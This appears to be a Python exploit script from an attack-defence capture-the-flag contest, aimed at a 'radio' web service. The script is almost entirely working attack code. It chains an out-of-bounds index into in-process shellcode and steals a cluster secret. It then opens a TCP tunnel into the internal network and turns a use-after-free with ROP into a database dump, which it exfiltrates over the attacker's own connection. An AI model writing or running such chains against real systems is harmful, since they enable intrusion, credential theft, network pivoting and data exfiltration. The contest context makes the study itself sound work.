#!/usr/bin/env python3
"""End-to-end v3 exploit with combat flag read (no docker logs).

Chain:
  1. Front v3 OOB (g_ping_table[api_version]) -> shellcode in-process -> steal
     cluster_secret and expose a TCP tunnel to the internal network.
  2. COMMENT unlink-UAF -> controlled indirect call -> ROP ->
     db_dump_comments(); the dump is sent back with send(fd, MSG_NOSIGNAL) over
     the attacker's own RPC connection (the tunnel), so no access to the team's
     docker logs is needed.

Usage:
  RADIO_HOST=<team-ip> RADIO_PORT=8080 python3 run_v3.py
  ATTACK_DATA='{"vuln":2,"username":"u_...","playlist_id":N}' \
    RADIO_HOST=<team-ip> RADIO_PORT=8080 python3 run_v3.py
Without ATTACK_DATA the script plants its own victim comment with a random
flag and proves it can steal it.
"""
import json, os, random, socket, string, struct, sys, time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import requests
import front_inprocess as R
import v2_inprocess as v2
import v3_inprocess as v3mod
import v3_comment_rce as cmt

HOST = os.environ.get("RADIO_HOST", "127.0.0.1")
PORT = int(os.environ.get("RADIO_PORT", "8080"))
BASE = "http://%s:%d" % (HOST, PORT)


def _recvn(s, n, t=8):
    s.settimeout(t); b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            raise RuntimeError("connection closed")
        b += c
    return b


def _new_user(prefix):
    suff = "".join(random.choices(string.ascii_lowercase + string.digits, k=10))
    u, p = "%s_%s" % (prefix, suff), "pw_" + suff
    s = requests.Session()
    s.post(BASE + "/register", json={"username": u, "password": p}, timeout=8)
    r = s.post(BASE + "/login", json={"username": u, "password": p}, timeout=8)
    return s, u, r.json()["user_id"], s.cookies.get("session")


def main():
    loc = json.loads(os.environ["ATTACK_DATA"]) if os.environ.get("ATTACK_DATA") else None

    _, au, auid, atok = _new_user("atk")
    flag = None
    if not loc:
        flag = "".join(random.choices(string.ascii_uppercase + string.digits, k=31)) + "="
        vsess, vu, _, _ = _new_user("victim")
        r = vsess.post(BASE + "/playlists", json={"title": "victim"}, timeout=8)
        pid = r.json()["playlist_id"]
        vsess.post(BASE + "/playlists/%d/comments" % pid, json={"body": flag}, timeout=8)
        print("[*] victim comment on playlist %d flag=%s" % (pid, flag))

    v = v3mod.V3(HOST, PORT)
    v.leak()
    t = v.stage_shellcode(v2.SC2)           # Front OOB RCE -> secret + tunnel
    secret = v.secret
    print("[*] stolen cluster_secret:", secret.decode(errors="replace"))

    cip = R.service_ip(3, "comment")        # org-side discovery; tunnel does the connect
    t.settimeout(8)
    t.sendall(socket.inet_aton(cip) + struct.pack("!H", 9004))
    st = _recvn(t, 1)
    if st != b"\x00":
        raise RuntimeError("tunnel connect to comment failed: %r" % st)

    base, blob = cmt.exploit(t, secret, atok, exfil_fds=range(3, 17))
    print("[*] COMMENT base:", hex(base))
    flags = [f.decode() for f in cmt.FLAG_RE.findall(blob)]
    print("[+] flags read over the RPC connection:", flags)
    if flag:
        assert flag in flags, "flag not stolen"
        print("[+] OK")


if __name__ == "__main__":
    main()
